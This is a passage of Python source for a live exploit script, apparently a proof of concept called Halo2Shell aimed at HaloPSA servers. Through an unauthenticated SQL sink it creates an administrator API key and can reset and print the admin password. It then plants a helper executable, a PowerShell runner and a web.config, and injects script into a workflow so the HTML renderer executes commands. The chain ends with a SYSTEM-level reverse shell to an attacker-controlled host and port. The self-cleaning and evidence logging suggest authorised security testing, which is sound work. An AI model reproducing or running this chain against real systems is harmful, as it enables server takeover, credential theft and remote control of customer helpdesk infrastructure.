def save_evidence(path: Path, ev: dict, secret_values: list[str | None] | None = None) -> None:
    assert_no_secrets_in_evidence(ev, secret_values or [])
    path.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
    temp = path.with_name(path.name + ".tmp")
    temp.write_text(json.dumps(ev, indent=2, sort_keys=True, default=str) + "\n")
    os.chmod(temp, 0o600)
    os.replace(temp, path)


def relpath(path: Path) -> str:
    try:
        return str(path.resolve().relative_to(ROOT.resolve()))
    except ValueError:
        return str(path.resolve())


def default_evidence_path(nonce: str) -> Path:
    stamp = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")
    return HERE / "evidence" / "runs" / f"unauth-system-{stamp}-{nonce}.json"


# ---------------------------------------------------------------------------
# Live exploit
# ---------------------------------------------------------------------------

def run_exploit(args: argparse.Namespace, nonce: str, origin: str,
                callback_host: str, helper: Path, helper_source: Path,
                listener_proc: subprocess.Popen | None, listener_path: Path,
                evidence_path: Path, observed_build: dict, build_matched: bool) -> int:
    helper_bytes = helper.read_bytes()
    helper_sha = sha256_bytes(helper_bytes)
    helper_source_sha = sha256_bytes(helper_source.read_bytes()) if helper_source.is_file() else None
    client = HaloClient(origin, args.http_timeout)

    web_root = args.web_root
    static_prefix = args.static_prefix
    app_id = str(uuid.uuid4())
    client_id = str(uuid.uuid4())
    api_key = f"{client_id}-1-{secrets.token_urlsafe(27)}"
    key_hash = base64.b64encode(hashlib.sha256(api_key.encode()).digest()).decode()
    marker = f"HALOPSA-OP-{nonce}"
    admin_password = generate_admin_password(24) if args.reset_admin_password else None

    ev: dict = {
        "schema_version": 2,
        "chain": "06-live-unauth-rce-to-system-reverse-shell",
        "chain_version": CHAIN_VERSION,
        "at": now_utc(),
        "target": origin,
        "mode": "live-operator" if args.retain_admin_key else "live-self-cleaning",
        "build": {
            "observed": observed_build,
            "expected": {
                "application": args.expected_app_version,
                "database": args.expected_database_version,
            },
            "matched": build_matched,
        },
        "nonce": nonce,
        "helper": {
            "path": relpath(helper),
            "bytes": len(helper_bytes),
            "sha256": helper_sha,
            "source_sha256": helper_source_sha,
            "technique": "objref-in-Stat / McpManagementService",
        },
        "admin_api": {
            "app_id": None,
            "agent_id": args.admin_agent_id,
            "scope": "all",
            "ttl_minutes": args.key_ttl_minutes,
            "retain_after_run": bool(args.retain_admin_key),
            "printed_to_stdout": bool(args.print_admin_key),
            "key_file": relpath(Path(args.key_file)) if args.key_file else None,
            "expires_at_utc": None,
        },
        "callback": {
            "host": callback_host,
            "port": args.tcp_port,
            "listener_evidence": relpath(listener_path),
        },
        "admin_account": {
            "agent_id": args.admin_agent_id,
            "username": None,
            "email": None,
            "reset_requested": bool(args.reset_admin_password),
            "password_reset": False,
            "password_printed": False,
            "login_verified": False,
            "policy": None,
        },
        "runtime": {},
        "baseline": None,
        "checks": {},
        "cleanup": {},
        "exception": None,
    }
    state = {
        "app_created": False,
        "baseline": None,
        "control_changed": False,
        "reserved": False,
        "reserve_id": None,
        "emailstore_ids": [],
        "template_id": None,
        "workflow_id": None,
        "ticket_id": None,
        "paths": {},
        "files_written": False,
        "exploit_triggered": False,
        "tool_log_complete": False,
        "helper_exit_zero": False,
        "listener_connected": False,
        "system_identity": False,
        "files_clean": False,
        "listener_returncode": None,
    }

    def save() -> None:
        save_evidence(evidence_path, ev, [api_key, admin_password])

    try:
        log(args, "creating temporary Administrator API application through the anonymous SQL sink")
        created = asset_action_sql(client, insert_api_app_sql(
            app_id, client_id, key_hash, args.admin_agent_id, args.key_ttl_minutes, marker,
        ))
        ev["runtime"]["sql_app_create"] = created
        if created.get("status") != 201:
            raise ExploitError(f"temporary Administrator API application creation returned HTTP {created.get('status')}")
        state["app_created"] = True
        ev["admin_api"]["app_id"] = app_id
        save()
        log(args, f"temporary Administrator API application created: {app_id}")

        if args.print_admin_key:
            print(f"HALOPSA_TEMP_ADMIN_API_KEY={api_key}", flush=True)
            print(f"HALOPSA_TEMP_ADMIN_APP_ID={app_id}", flush=True)
        if args.key_file:
            write_key_file(Path(args.key_file), api_key)
            log(args, f"temporary Administrator API key written to mode-0600 file {args.key_file}")

        baseline_response = client.api("GET", "/api/SetupTabGroup", api_key=api_key)
        ev["checks"]["admin_api_key_works"] = baseline_response.status_code == 200
        if baseline_response.status_code != 200:
            raise ExploitError(f"temporary Administrator API key failed AdminOnly baseline (HTTP {baseline_response.status_code})")

        expiry = sql_scalar(client, api_key, (
            "SELECT TOP 1 N'1' AS id, CONVERT(nvarchar(33), apiKey1ExpiryDate, 127) AS display "
            f"FROM NHD_IDENTITY_APPLICATION WHERE Id=N'{app_id}';"
        ), "admin_key_expiry")
        ev["admin_api"]["expires_at_utc"] = expiry
        save()

        if args.reset_admin_password:
            log(args, f"resetting Administrator agent {args.admin_agent_id} password")
            identity, policy, reset_status, admin_password = reset_admin_password_via_api(
                client, api_key, args.admin_agent_id, admin_password
            )
            ev["admin_account"].update({
                "username": identity["username"],
                "email": identity["email"],
                "password_reset": True,
                "reset_http_status": reset_status,
                "policy": policy,
            })
            safe_username = str(identity["username"]).replace("\r", " ").replace("\n", " ")
            safe_email = str(identity["email"] or "").replace("\r", " ").replace("\n", " ")
            print(f"HALOPSA_ADMIN_USERNAME={safe_username}", flush=True)
            if safe_email:
                print(f"HALOPSA_ADMIN_EMAIL={safe_email}", flush=True)
            print(f"HALOPSA_ADMIN_PASSWORD={admin_password}", flush=True)
            print(f"HALOPSA_ADMIN_AGENT_ID={args.admin_agent_id}", flush=True)
            ev["admin_account"]["password_printed"] = True
            ev["checks"]["admin_password_reset"] = True
            state.setdefault("deliberate_leftover", []).append(
                f"Administrator agent {args.admin_agent_id} ({safe_username}) password changed; new credentials printed"
            )
            save()
            login_result = verify_admin_login(origin, identity["username"], admin_password, args.http_timeout)
            ev["admin_account"]["login_verification"] = login_result
            ev["checks"]["admin_password_login_verified"] = bool(login_result.get("passed"))
            if not ev["checks"]["admin_password_login_verified"]:
                raise ExploitError(
                    f"administrator password was reset but login verification failed (HTTP {login_result.get('status')})"
                )
            save()

        log(args, "reserving a non-colliding EmailStore anchor")
        reservation, selection = choose_anchor(client, api_key, web_root)
        state["reserve_id"] = reservation
        ev["runtime"]["anchor_selection"] = selection
        ev["runtime"]["emailstore_anchor"] = reservation
        for offset in (0, 1, 2):
            if directory_exists(client, api_key, web_root + rf"\Attachments\SentItems\{reservation + offset}"):
                raise ExploitError(f"requested EmailStore anchor collides with directory {reservation + offset}")
        reserve_sql = (
            "SET NOCOUNT ON; "
            f"IF EXISTS(SELECT 1 FROM EmailStore WHERE ESID={reservation}) THROW 51090,N'reservation collision',1; "
            f"INSERT INTO EmailStore(ESID) VALUES({reservation}); "
            "SELECT N'1' AS id,CAST(MAX(ESID) AS nvarchar(20)) AS display FROM EmailStore;"
        )
        reserved_max = sql_scalar(client, api_key, dynamic_exec(reserve_sql), "reserve_emailstore_anchor")
        if not reserved_max.isdigit() or int(reserved_max) != reservation:
            raise ExploitError(f"could not reserve EmailStore anchor {reservation}; max is {reserved_max!r}")
        state["reserved"] = True
        save()

        baseline = control_baseline(client, api_key)
        state["baseline"] = baseline
        ev["baseline"] = baseline
        web_root_state = sql_fileexist(client, api_key, web_root)
        sentitems_state = sql_fileexist(client, api_key, web_root + r"\Attachments\SentItems")
        ev["runtime"]["web_root_state"] = web_root_state
        ev["runtime"]["sentitems_state"] = sentitems_state
        if "isdir=1" not in web_root_state:
            raise ExploitError("API web root was not confirmed as a directory")
        if "isdir=1" not in sentitems_state:
            raise ExploitError("Attachments\\SentItems was not confirmed as a directory")

        state["control_changed"] = True
        ev["runtime"]["control_set"] = set_control_values(client, api_key, {
            "sched": 0,
            "outgoing": False,
            "reportdir": web_root,
            "senddb": False,
            "webmail": False,
        })
        if ev["runtime"]["control_set"]["flags_status"] not in (200, 201):
            raise ExploitError("Control flag update failed")
        active = control_baseline(client, api_key)
        ev["runtime"]["control_active"] = active
        if not (
            active["sched"] == 0
            and not active["outgoing"]
            and active["reportdir"] == web_root
            and not active["senddb"]
            and not active["webmail"]
        ):
            raise ExploitError("control flags did not enter the required reversible state")
        save()

        log(args, "staging child web.config, preflight, helper, runner, and payload")
        web_config = (
            '<?xml version="1.0" encoding="utf-8"?>\n'
            "<configuration>\n  <system.webServer>\n"
            '    <httpProtocol><customHeaders><add name="X-Raven-Child-Config" value="' + nonce + '" /></customHeaders></httpProtocol>\n'
            '    <httpErrors errorMode="Detailed" />\n'
            '    <handlers accessPolicy="Read, Script">\n      <clear />\n'
            '      <add name="ravenStatic" path="*.rxt" verb="GET,HEAD" modules="StaticFileModule" resourceType="File" requireAccess="Read" />\n'
            "    </handlers>\n"
            '    <staticContent><clear /><mimeMap fileExtension=".rxt" mimeType="text/plain" /></staticContent>\n'
            "  </system.webServer>\n</configuration>\n"
        )
        tool_log_name = f"t-{nonce}.rxt"
        preflight_name = f"p-{nonce}.rxt"
        payload_name = f"w-{nonce}.js"
        helper_name = f"h-{nonce}.exe"
        run_name = f"r-{nonce}.ps1"
        preflight_token = "RAVEN-PRIVESC-REVERSE-" + nonce
        expected_esid1 = reservation + 1
        d1_expected = web_root + rf"\Attachments\SentItems\{expected_esid1}\\"
        run_template = r"""$ErrorActionPreference = 'Stop'
$d = '__D1__'
$sp = Join-Path $d '__HELPER__'
$h = (Get-FileHash -LiteralPath $sp -Algorithm SHA256).Hash
if ($h -ne '__HELPER_SHA__') { throw ('helper hash mismatch: ' + $h) }
& $sp --reverse '__CB_HOST__' __TCP_PORT__ '__NONCE__'
Write-Output ('HELPER_EXIT=' + $LASTEXITCODE)
"""
        run_script = (
            run_template.replace("__D1__", d1_expected.rstrip("\\"))
            .replace("__HELPER__", helper_name)
            .replace("__HELPER_SHA__", helper_sha.upper())
            .replace("__CB_HOST__", callback_host)
            .replace("__TCP_PORT__", str(args.tcp_port))
            .replace("__NONCE__", nonce)
        )
        esid1, meta1 = create_emailstore(client, api_key, nonce, "STATIC", [
            {"filename": "web.config", "data_base64": data_uri(web_config.encode())},
            {"filename": preflight_name, "data_base64": data_uri(preflight_token.encode())},
            {"filename": helper_name, "data_base64": data_uri(helper_bytes)},
            {"filename": run_name, "data_base64": data_uri(run_script.encode())},
        ])
        ev["runtime"]["static_emailstore"] = meta1
        if esid1 is None or esid1 <= 0:
            raise ExploitError(f"static EmailStore creation failed: HTTP {meta1.get('status')}")
        if esid1 != expected_esid1:
            raise ExploitError(f"first EmailStore id {esid1} was not reserved anchor successor {expected_esid1}")
        state["emailstore_ids"].append(esid1)
        state["files_written"] = True
        state["paths"].update({
            "e1": web_root + rf"\Attachments\SentItems\{esid1}",
            "web_config": web_root + rf"\Attachments\SentItems\{esid1}\web.config",
            "preflight": web_root + rf"\Attachments\SentItems\{esid1}\{preflight_name}",
            "helper": web_root + rf"\Attachments\SentItems\{esid1}\{helper_name}",
            "run_ps1": web_root + rf"\Attachments\SentItems\{esid1}\{run_name}",
        })
        ev["runtime"]["paths"] = state["paths"]
        save()

        preflight_path = static_prefix + str(esid1) + "/" + preflight_name
        preflight_url = origin + preflight_path
        preflight = client.request("GET", preflight_path, timeout=20)
        ev["runtime"]["preflight"] = {
            "status": preflight.status_code,
            "bytes": len(preflight.content),
            "armed": preflight_token in preflight.text,
        }
        if preflight.status_code != 200 or preflight_token not in preflight.text:
            raise ExploitError(f"static child-config preflight failed: HTTP {preflight.status_code}")

        d1_hard = web_root + "\\Attachments\\SentItems\\" + str(esid1) + "\\"
        d2_hard = web_root + "\\Attachments\\SentItems\\" + str(esid1 + 1) + "\\"
        privesc_body = (
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe "
            f'-NoProfile -ExecutionPolicy Bypass -File "{d1_hard}{run_name}" '
            "& echo ===OUTER_PRIVESC_DONE==="
        )
        try:
            import build_command_exploit as payload_builder
            payload_js = payload_builder.build_command(
                nonce, privesc_body, tool_log_name, preflight_name, payload_name,
                (d1_hard, d2_hard), ping_count=12, extra_files=(helper_name, run_name),
            )
        except Exception as exc:
            raise ExploitError(f"payload build failed: {exc}") from exc
        esid2, meta2 = create_emailstore(client, api_key, nonce, "PAYLOAD", [
            {"filename": payload_name, "data_base64": data_uri(payload_js.encode())},
        ])
        ev["runtime"]["payload_emailstore"] = meta2
        if esid2 is None or esid2 <= 0:
            raise ExploitError(f"payload EmailStore creation failed: HTTP {meta2.get('status')}")
        if esid2 != esid1 + 1:
            raise ExploitError(f"EmailStore ids were not consecutive: {esid1}, {esid2}")
        state["emailstore_ids"].append(esid2)
        state["paths"].update({
            "e2": web_root + rf"\Attachments\SentItems\{esid2}",
            "payload": web_root + rf"\Attachments\SentItems\{esid2}\{payload_name}",
        })
        ev["runtime"]["paths"] = state["paths"]
        ev["runtime"]["payload"] = {
            "bytes": len(payload_js),
            "sha256": sha256_bytes(payload_js.encode()),
            "ping_delay_seconds": 11,
        }

        e1_path = web_root.replace("\\", "/") + f"/Attachments/SentItems/{esid1}/"
        e2_file = web_root.replace("\\", "/") + f"/Attachments/SentItems/{esid2}/{payload_name}"
        e2_url = "file:///" + quote(e2_file, safe="/:")
        stage = (f'"><script>var E=\'{e1_path}\';</script>'
                 f'<script src="{e2_url}"></script>')
        ev["runtime"]["stage"] = {"length": len(stage), "e1_path": e1_path, "e2_url": e2_url}
        if len(stage) > 255:
            raise ExploitError(f"workflow injection stage is {len(stage)} characters, over the 255-character limit")

        log(args, "creating disposable EmailTemplate, Workflow, and Ticket")
        template_response = client.api("POST", "/api/EmailTemplate", api_key=api_key, json=[{
            "name": "RAVEN-WKHTML-TEMPLATE-" + nonce,
            "description": "Controlled reversible wkhtml proof fixture",
            "header_text": "RAVEN",
            "body_text": "RAVEN",
            "body_html": "$WORKFLOWPROGRESS",
            "use": 0,
            "type": 0,
        }])
        template_id = obj_id(json_body(template_response))
        ev["runtime"]["email_template"] = {"status": template_response.status_code, "id": template_id}
        if template_response.status_code not in (200, 201) or not template_id:
            raise ExploitError("EmailTemplate creation failed")
        state["template_id"] = template_id
        save()

        workflow_response = client.api("POST", "/api/Workflow", api_key=api_key, json=[{
            "name": f"RAVEN-WKHTML-FLOW-{nonce}",
            "note": "Controlled reversible wkhtml proof fixture",
            "notinuse": False,
            "active": True,
            "stages": [{"sequence": 1, "name": stage, "type": 1}],
        }])
        workflow_id = obj_id(json_body(workflow_response))
        ev["runtime"]["workflow"] = {"status": workflow_response.status_code, "id": workflow_id}
        if workflow_response.status_code not in (200, 201) or not workflow_id:
            raise ExploitError("Workflow creation failed")
        state["workflow_id"] = workflow_id
        save()

        ticket_response = client.api("POST", "/api/Tickets", api_key=api_key, json=[{
            "summary": "===OUTER_PRIVESC_DONE===-ticket",
            "details": "Controlled reversible wkhtml proof fixture",
            "impact": 1,
            "urgency": 1,
            "workflow_id": workflow_id,
            "workflow_step": 1,
            "_isimport": True,
            "_importtype": "slack",
            "_novalidate": True,
            "_ignore_mandatory": True,
            "_dont_fire_automations": True,
            "_prevent_outgoing": True,
            "sendack": False,
        }])
        ticket_id = obj_id(json_body(ticket_response))
        ev["runtime"]["ticket"] = {"status": ticket_response.status_code, "id": ticket_id}
        if ticket_response.status_code not in (200, 201) or not ticket_id:
            raise ExploitError("Ticket creation failed")
        state["ticket_id"] = ticket_id
        save()

        tool_log_path = web_root + rf"\Attachments\SentItems\{esid1}\{tool_log_name}"
        state["paths"]["tool_log"] = tool_log_path
        paths = state["paths"]
        ev["runtime"]["paths"] = paths
        ev["runtime"]["tool_log_path"] = static_prefix + str(esid1) + "/" + tool_log_name
        ev["runtime"]["tool_log_url"] = origin + ev["runtime"]["tool_log_path"]
        save()

        log(args, "triggering workflow preview -> CoreHtmlToImage -> wkhtmltoimage")
        state["exploit_triggered"] = True
        trigger_started = time.time()
        try:
            trigger = client.api("POST", "/api/EmailTemplate/preview", api_key=api_key, json={
                "id": template_id,
                "ticket_to_preview": ticket_id,
            })
            ev["runtime"]["preview_trigger"] = {
                "status": trigger.status_code,
                "bytes": len(trigger.content),
                "note": "HTTP 500 is expected when the renderer crashes after native execution",
            }
        except Exception as exc:
            ev["runtime"]["preview_trigger"] = {"exception": type(exc).__name__ + ": " + str(exc)[:300]}
        save()

        log(args, "waiting for native marker and one-shot SYSTEM shell evidence")
        deadline = time.time() + args.listener_timeout
        tool_log_body = ""
        tool_log_done = False
        listener_obj = None
        listener_done = False
        while time.time() < deadline:
            if not tool_log_done:
                try:
                    log_response = client.request("GET", ev["runtime"]["tool_log_path"], timeout=10)
                    if log_response.status_code == 200:
                        tool_log_body = log_response.text[:40000]
                        tool_log_done = (
                            "===OUTER_PRIVESC_DONE===" in tool_log_body
                            and "HELPER_EXIT=" in tool_log_body
                        )
                except Exception:
                    pass
            if not listener_done and listener_path.is_file():
                try:
                    candidate = json.loads(listener_path.read_text())
                    if isinstance(candidate, dict) and ("checks" in candidate or "error" in candidate):
                        listener_obj = candidate
                        listener_done = True
                except Exception:
                    pass
            if tool_log_done and listener_done:
                break
            time.sleep(0.35)

        state["tool_log_complete"] = "===OUTER_PRIVESC_DONE===" in tool_log_body
        state["helper_exit_zero"] = "HELPER_EXIT=0" in tool_log_body
        ev["checks"]["tool_invocation_completed"] = state["tool_log_complete"]
        ev["checks"]["helper_exit_zero"] = state["helper_exit_zero"]
        ev["runtime"]["tool_log_excerpt"] = tool_log_body[-1800:]

        if listener_obj is not None:
            listener_checks = listener_obj.get("checks") or {}
            ev["runtime"]["reverse_shell"] = {
                "evidence": relpath(listener_path),
                "connected": listener_obj.get("connected"),
                "peer": listener_obj.get("peer"),
                "checks": listener_checks,
                "passed": listener_obj.get("passed"),
                "error": listener_obj.get("error"),
            }
            state["listener_connected"] = bool(
                listener_obj.get("connected")
                and listener_obj.get("nonce") == nonce
                and listener_checks.get("banner_nonce")
            )
            state["system_identity"] = bool(
                listener_checks.get("system_identity")
                and listener_checks.get("administrators_group")
                and listener_checks.get("system_mandatory_level")
                and listener_checks.get("confirmation_marker")
            )
        else:
            ev["runtime"]["reverse_shell"] = {"evidence": relpath(listener_path), "present": False}
        ev["checks"]["reverse_shell_connected"] = state["listener_connected"]
        ev["checks"]["system_identity_over_shell"] = state["system_identity"]
        save()

        log(args, "waiting for the payload's scheduled file cleanup")
        cleanup_deadline = trigger_started + args.cleanup_timeout
        while time.time() < cleanup_deadline:
            state_now = sql_fileexist(client, api_key, paths["tool_log"])
            if state_now.startswith("exists=0"):
                time.sleep(0.7)
                break
            time.sleep(1.5)

    except Exception as exc:
        ev["exception"] = type(exc).__name__ + ": " + str(exc)[:1200]
        log(args, "exploit path failed: " + ev["exception"])
    finally:
        # ------------------------------------------------------------------
        # Cleanup and postcondition verification
        # ------------------------------------------------------------------
        paths = state.get("paths") or {}
        cleanup = ev["cleanup"]
        if state["files_written"] and paths:
            exact_files = {
                name: paths[name]
                for name in ("tool_log", "web_config", "preflight", "helper", "run_ps1", "payload")
                if paths.get(name)
            }
            try:
                cleanup["file_exists_after"] = {name: sql_fileexist(client, api_key, path) for name, path in exact_files.items()}
                if paths.get("e1"):
                    cleanup["e1_after"] = sql_fileexist(client, api_key, paths["e1"])
                if paths.get("e2"):
                    cleanup["e2_after"] = sql_fileexist(client, api_key, paths["e2"])
                state["files_clean"] = (
                    bool(exact_files)
                    and all(path_absent(state_value) for state_value in cleanup["file_exists_after"].values())
                    and (not paths.get("e1") or path_absent(cleanup.get("e1_after")))
                    and (not paths.get("e2") or path_absent(cleanup.get("e2_after")))
                )
            except Exception as exc:
                cleanup["filesystem_check_error"] = type(exc).__name__ + ": " + str(exc)[:400]
            if not state["files_clean"]:
                cleanup["manual_cleanup_required"] = [
                    candidate for candidate in (paths.get("e1"), paths.get("e2")) if candidate
                ]
            ev["checks"]["filesystem_cleanup_complete"] = state["files_clean"]
        else:
            ev["checks"]["filesystem_cleanup_complete"] = True

        if state["app_created"]:
            # Remove only fixtures created by this run while the temporary key is still valid.
            try:
                if state["ticket_id"]:
                    workflow_attachments = sql_rows(client, api_key, dynamic_exec(
                        "SET NOCOUNT ON; SELECT CAST(atid AS nvarchar(20)) AS id, CAST(atid AS nvarchar(20)) AS display "
                        f"FROM Attachment WHERE atfilename=N'Workflow-progress-{state['ticket_id']}.jpeg';"
                    ), "find_workflow_attachments")
                    ids = [int(row["display"]) for row in workflow_attachments if str(row.get("display", "")).isdigit()]
                    if ids:
                        sql_rows(client, api_key, dynamic_exec(
                            "SET NOCOUNT ON; DELETE FROM Attachment WHERE atid IN (" + ",".join(str(x) for x in ids) + "); "
                            "SELECT N'1' AS id, N'deleted' AS display;"
                        ), "delete_workflow_attachments")
                    cleanup["workflow_attachment_ids"] = sorted(set(ids))

                ids_for_db = list(dict.fromkeys(state["emailstore_ids"] + ([state["reserve_id"]] if state["reserved"] else [])))
                if ids_for_db:
                    id_list = ",".join(str(x) for x in ids_for_db)
                    sql_rows(client, api_key, dynamic_exec(
                        "SET NOCOUNT ON; DELETE FROM Attachment WHERE attype=13 AND atuniqueid IN (" + id_list + "); "
                        "SELECT N'1' AS id, N'deleted' AS display;"
                    ), "delete_emailstore_attachment_rows")
                    for esid in state["emailstore_ids"]:
                        response = client.api("DELETE", f"/api/EmailStore/{esid}", api_key=api_key)
                        cleanup.setdefault("emailstores", []).append({"id": esid, "status": response.status_code})
                    sql_rows(client, api_key, dynamic_exec(
                        "SET NOCOUNT ON; DELETE FROM EmailStore WHERE esid IN (" + id_list + "); "
                        "SELECT N'1' AS id, N'deleted' AS display;"
                    ), "delete_emailstore_rows")

                if state["ticket_id"]:
                    delete_ticket = client.api("DELETE", f"/api/Tickets/{state['ticket_id']}", api_key=api_key)
                    get_ticket = client.api("GET", f"/api/Tickets/{state['ticket_id']}", api_key=api_key)
                    cleanup["ticket"] = {"id": state["ticket_id"], "delete": delete_ticket.status_code, "after_get": get_ticket.status_code}
                if state["workflow_id"]:
                    delete_workflow = client.api("DELETE", f"/api/Workflow/{state['workflow_id']}", api_key=api_key)
                    cleanup["workflow"] = {"id": state["workflow_id"], "status": delete_workflow.status_code}
                if state["template_id"]:
                    delete_template = client.api("DELETE", f"/api/EmailTemplate/{state['template_id']}", api_key=api_key)
                    cleanup["email_template_delete"] = delete_template.status_code

                if state["control_changed"] and state["baseline"]:
                    cleanup["restore_control"] = set_control_values(client, api_key, state["baseline"])
                    final_control = control_baseline(client, api_key)
                    cleanup["final_control"] = final_control
                    original = state["baseline"]
                    ev["checks"]["control_restored"] = bool(
                        final_control["sched"] == original["sched"]
                        and final_control["outgoing"] == original["outgoing"]
                        and final_control["reportdir"] == original["reportdir"]
                        and final_control["senddb"] == original["senddb"]
                        and final_control["webmail"] == original["webmail"]
                    )
                else:
                    ev["checks"]["control_restored"] = True
            except Exception as exc:
                cleanup["db_cleanup_error"] = type(exc).__name__ + ": " + str(exc)[:600]

            if args.retain_admin_key:
                # Deliberate operator-requested leftover: only the time-bounded API application remains.
                try:
                    alive = client.api("GET", "/api/SetupTabGroup", api_key=api_key)
                    exists = sql_scalar(client, api_key, (
                        "SELECT TOP 1 N'1' AS id, CAST(COUNT(*) AS nvarchar(20)) AS display "
                        f"FROM NHD_IDENTITY_APPLICATION WHERE Id=N'{app_id}';"
                    ), "retained_admin_app_exists")
                    cleanup["admin_key"] = {
                        "app_id": app_id,
                        "retained": True,
                        "http_status": alive.status_code,
                        "app_exists": exists.strip() == "1",
                        "expires_at_utc": ev["admin_api"].get("expires_at_utc"),
                    }
                    ev["checks"]["admin_key_retained_live"] = alive.status_code == 200 and exists.strip() == "1"
                    ev["checks"]["temp_key_revoked"] = False
                    state.setdefault("deliberate_leftover", []).extend([
                        f"NHD_IDENTITY_APPLICATION id={app_id} (time-bounded API key; expires {ev['admin_api'].get('expires_at_utc')})",
                        f"NHD_Identity_ApplicationScope ApplicationId={app_id} (Description=all)",
                    ])
                except Exception as exc:
                    cleanup["admin_key_error"] = type(exc).__name__ + ": " + str(exc)[:400]
                    ev["checks"]["admin_key_retained_live"] = False
            else:
                try:
                    deleted = fieldinfo_sql(client, api_key, dynamic_exec(delete_api_app_sql(app_id)), "delete_temp_app")
                    cleanup["temp_app_delete"] = deleted
                    dead = client.api("GET", "/api/SetupTabGroup", api_key=api_key)
                    cleanup["key_after_revoke_status"] = dead.status_code
                    ev["checks"]["temp_key_revoked"] = dead.status_code == 401 and deleted.get("http_status") in (200, 207)
                except Exception as exc:
                    cleanup["temp_app_delete_error"] = type(exc).__name__ + ": " + str(exc)[:400]
                    ev["checks"]["temp_key_revoked"] = False

        if listener_proc is not None:
            try:
                if listener_proc.poll() is None:
                    try:
                        listener_proc.wait(timeout=3)
                    except subprocess.TimeoutExpired:
                        listener_proc.terminate()
                        try:
                            listener_proc.wait(timeout=3)
                        except subprocess.TimeoutExpired:
                            listener_proc.kill()
                            listener_proc.wait(timeout=2)
                state["listener_returncode"] = listener_proc.returncode
                cleanup["listener_process_returncode"] = listener_proc.returncode
                cleanup["listener_stderr_excerpt"] = (listener_proc.stderr.read() if listener_proc.stderr else "")[:600]
            except Exception as exc:
                cleanup["listener_cleanup_error"] = type(exc).__name__ + ": " + str(exc)[:300]

        if state.get("deliberate_leftover"):
            cleanup["deliberate_leftover"] = state["deliberate_leftover"]
        if listener_proc is not None:
            ev["checks"]["listener_process_clean_exit"] = (
                cleanup.get("listener_process_returncode") == 0
            )

    required = [
        "admin_api_key_works",
        "tool_invocation_completed",
        "helper_exit_zero",
        "reverse_shell_connected",
        "system_identity_over_shell",
        "filesystem_cleanup_complete",
        "control_restored",
    ]
    if args.retain_admin_key:
        required.append("admin_key_retained_live")
    else:
        required.append("temp_key_revoked")
    if listener_proc is not None:
        required.append("listener_process_clean_exit")
    if args.reset_admin_password:
        required.extend(["admin_password_reset", "admin_password_login_verified"])

    ev["completed_at"] = now_utc()
    ev["passed"] = all(ev["checks"].get(key) is True for key in required)
    ev["cleanup_completed"] = bool(
        ev["checks"].get("filesystem_cleanup_complete")
        and ev["checks"].get("control_restored")
        and (ev["checks"].get("temp_key_revoked") or ev["checks"].get("admin_key_retained_live"))
    )
    save()

    summary = {
        "passed": ev["passed"],
        "target": origin,
        "nonce": nonce,
        "app_id": app_id,
        "admin_api_key_printed": bool(args.print_admin_key),
        "admin_api_key_retained": bool(args.retain_admin_key),
        "admin_api_key_expires_at_utc": ev["admin_api"].get("expires_at_utc"),
        "admin_password_reset": bool(ev["checks"].get("admin_password_reset")),
        "admin_username": ev["admin_account"].get("username"),
        "admin_email": ev["admin_account"].get("email"),
        "admin_password_printed": bool(ev["admin_account"].get("password_printed")),
        "admin_password_login_verified": bool(ev["checks"].get("admin_password_login_verified")),
        "checks": ev["checks"],
        "listener_evidence": relpath(listener_path),
        "evidence": relpath(evidence_path),
        "exception": ev.get("exception"),
        "deliberate_leftover": state.get("deliberate_leftover", []),
        "manual_cleanup_required": ev.get("cleanup", {}).get("manual_cleanup_required", []),
    }
    print(json.dumps(summary, sort_keys=True), flush=True)

    if not ev["passed"]:
        if ev.get("exception"):
            return EXIT_EXPLOIT
        if not (ev["checks"].get("filesystem_cleanup_complete") and ev["checks"].get("control_restored")):
            return EXIT_CLEANUP
        if not ev["checks"].get("temp_key_revoked") and not args.retain_admin_key:
            return EXIT_CLEANUP
        return EXIT_EXPLOIT
    return EXIT_OK


# ---------------------------------------------------------------------------
# Modes and CLI
# ---------------------------------------------------------------------------

def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="poc.sh",
        description=__doc__,
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "Examples:\n"
            "  ./poc.sh --target https://10.30.1.202\n"
            "  ./poc.sh --target https://10.30.1.202 --check\n"
            "  ./poc.sh --target https://10.30.1.202 --dry-run\n"
            "  ./poc.sh --target https://10.30.1.202 --no-print-admin-key --no-retain-admin-key\n"
            "  ./poc.sh --target https://10.30.1.202 --revoke-app-id UUID\n"
        ),
    )
    parser.add_argument("--version", action="version", version=f"Halo2Shell {CHAIN_VERSION}")
    parser.add_argument("--target", default=DEFAULT_TARGET, help=f"HTTPS target origin (default: {DEFAULT_TARGET})")
    modes = parser.add_mutually_exclusive_group()
    modes.add_argument("--dry-run", "--plan", dest="dry_run", action="store_true", help="show the live run plan with zero target requests")
    modes.add_argument("--check", "--preflight", dest="check", action="store_true", help="local checks plus one read-only GET /api/InstanceInfo")
    modes.add_argument("--revoke-app-id", metavar="UUID", help="revoke a retained HALOPSA-OP temporary API application through the SQL sink")

    parser.add_argument("--callback-host", default="auto", help="attacker listener IP, or auto to derive the local route address")
    parser.add_argument("--tcp-port", type=int, default=4444, help="attacker listener port (default: 4444)")
    parser.add_argument("--listener-timeout", type=int, default=None, help="seconds to wait for the shell/session (default: 150, or 1800 with --interactive)")
    parser.add_argument("--cleanup-timeout", type=int, default=75, help="seconds to wait for scheduled filesystem cleanup (default: 75)")
    parser.add_argument("--interactive", action="store_true", help="keep the SYSTEM shell attached to this terminal for interactive PowerShell commands")
    parser.add_argument("--no-manage-listener", action="store_true", help="use an external listener; --listener-evidence is then required")
    parser.add_argument("--listener-evidence", help="path to the one-shot listener JSON evidence")

    parser.add_argument("--web-root", default=DEFAULT_WEB_ROOT, help=rf"API web root (default: {DEFAULT_WEB_ROOT})")
    parser.add_argument("--static-prefix", default=DEFAULT_STATIC_PREFIX, help=f"static SentItems URL prefix (default: {DEFAULT_STATIC_PREFIX})")
    parser.add_argument("--admin-agent-id", type=int, default=DEFAULT_ADMIN_AGENT_ID, help=f"AgentID linked to the SQL-created API app (default: {DEFAULT_ADMIN_AGENT_ID})")
    parser.add_argument("--helper", default=str(DEFAULT_HELPER), help="compiled ObjrefSystemHelper.exe path")
    parser.add_argument("--helper-source", default=str(DEFAULT_HELPER_SOURCE), help="helper C# source path")
